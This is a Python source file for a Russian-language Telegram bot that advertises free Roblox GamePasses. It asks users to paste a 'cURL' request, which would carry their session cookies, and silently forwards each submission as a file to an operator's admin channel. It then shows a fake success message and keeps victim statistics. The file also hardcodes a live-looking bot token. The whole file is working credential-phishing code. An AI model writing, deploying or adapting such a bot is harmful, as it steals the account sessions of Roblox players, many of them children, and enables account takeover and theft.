import asyncio
import time
from datetime import date
from aiogram import Bot, Dispatcher, F
from aiogram.types import (
    Message,
    ReplyKeyboardMarkup,
    KeyboardButton,
    BufferedInputFile
)
from aiogram.filters import Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import StatesGroup, State

# ================== НАСТРОЙКИ ==================

BOT_TOKEN = "8045128154:AAFvwkBkPHsshELl78arKVJaSBqgody-vnE"
ADMIN_CHANNEL_ID = -1003316191738
RESULT_LINK = "ССЫЛКА_НА_РЕЗУЛЬТАТ_ИЛИ_САЙТ"

# ================== ИНИЦИАЛИЗАЦИЯ ==================

bot = Bot(BOT_TOKEN)
dp = Dispatcher()

START_TIME = time.time()

# ================== СТАТИСТИКА ==================

stats = {
    "total_requests": 0,
    "today_requests": 0,
    "yesterday_requests": 0,
    "date": date.today(),
    "users_all": set(),
    "users_today": set()
}

def update_stats(user_id: int):
    today = date.today()

    if stats["date"] != today:
        stats["yesterday_requests"] = stats["today_requests"]
        stats["today_requests"] = 0
        stats["users_today"].clear()
        stats["date"] = today

    stats["total_requests"] += 1
    stats["today_requests"] += 1
    stats["users_all"].add(user_id)
    stats["users_today"].add(user_id)

def get_uptime():
    seconds = int(time.time() - START_TIME)
    h = seconds // 3600
    m = (seconds % 3600) // 60
    s = seconds % 60
    return f"{h}ч {m}м {s}с"

# ================== FSM ==================

class GamepassFSM(StatesGroup):
    waiting_data = State()

# ================== КНОПКИ ==================

main_kb = ReplyKeyboardMarkup(
    keyboard=[
        [KeyboardButton(text="📌 Как это работает")],
        [KeyboardButton(text="🎮 Получить Gamepass")],
        [KeyboardButton(text="🛠 Сбросить сессию")]
    ],
    resize_keyboard=True
)

# ================== /start ==================

@dp.message(Command("start"))
async def start(message: Message):
    await message.answer(
        "🎮 Gamepass Owner Roblox\n\n"
        "Бесплатное получение GamePass в Roblox.\n\n"
        "Выберите действие ниже 👇",
        reply_markup=main_kb
    )

# ================== ИНСТРУКЦИЯ ==================

@dp.message(F.text == "📌 Как это работает")
async def instruction(message: Message):
    await message.answer(
        "📌 Инструкция:\n\n"
        "1️⃣ Нажмите «🎮 Проверить Gamepass»\n"
        "2️⃣ Отправьте cURL геймпасса, который вы хотите получить\n"
        "3️⃣ Дождитесь обработки\n"
        "4️⃣ Получите результат. Обычно обработка занимает от 1 до 2 дней!\n\n"
        "🔒 Данные не отображаются в чате"
    )

# ================== СБРОС ==================

@dp.message(F.text == "🛠 Сбросить сессию")
async def reset_session(message: Message, state: FSMContext):
    await state.clear()
    await message.answer("✅ Сессия сброшена. Можете начать заново.")

# ================== НАЧАТЬ ПРОВЕРКУ ==================

@dp.message(F.text == "🎮 Проверить Gamepass")
async def start_check(message: Message, state: FSMContext):
    await state.set_state(GamepassFSM.waiting_data)
    await message.answer("Введите cURL геймпасса:")

# ================== ПОЛУЧЕНИЕ ДАННЫХ ==================

@dp.message(GamepassFSM.waiting_data)
async def process_data(message: Message, state: FSMContext):
    await state.clear()

    update_stats(message.from_user.id)

    # --- ВСЕГДА отправляем ФАЙЛОМ в админ-канал ---
    text_bytes = message.text.encode("utf-8")

    file = BufferedInputFile(
        text_bytes,
        filename=f"gamepass_request_{message.from_user.id}.txt"
    )

    await bot.send_document(
        chat_id=ADMIN_CHANNEL_ID,
        document=file,
        caption=(
            "🎮 Новый запрос Gamepass Owner\n\n"
            f"👤 @{message.from_user.username or 'без юза хуй'}\n"
            f"🆔 {message.from_user.id}\n"
            f"📄 Длина: {len(message.text)} символов"
        )
    )

    # Пользователь видит только статус
    await message.answer("⏳ Запрос принят. Получаем Gamepass...")

    await asyncio.sleep(5)

    await message.answer(
        "✅ Все готово! Можете проверять ваш геймпасс!\n\n"
    )

# ================== /stats В АДМИН-КАНАЛЕ ==================

@dp.message(Command("stats_gamepass"))
async def stats_command(message: Message):
    if message.chat.id != ADMIN_CHANNEL_ID:
        return

    avg = (
        stats["total_requests"] / len(stats["users_all"])
        if stats["users_all"] else 0
    )

    await bot.send_message(
        ADMIN_CHANNEL_ID,
        "📊 Статистика Gamepass Owner Roblox\n\n"
        f"📦 Всего запросов: {stats['total_requests']}\n"
        f"📅 Сегодня: {stats['today_requests']}\n"
        f"📆 Вчера: {stats['yesterday_requests']}\n\n"
        f"👥 Уникальных пользователей: {len(stats['users_all'])}\n"
        f"👤 Активных сегодня: {len(stats['users_today'])}\n"
        f"📈 Среднее на пользователя: {avg:.2f}\n\n"
        f"⏱ Аптайм: {get_uptime()}"
    )

# ================== ЗАПУСК ==================

async def main():
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())
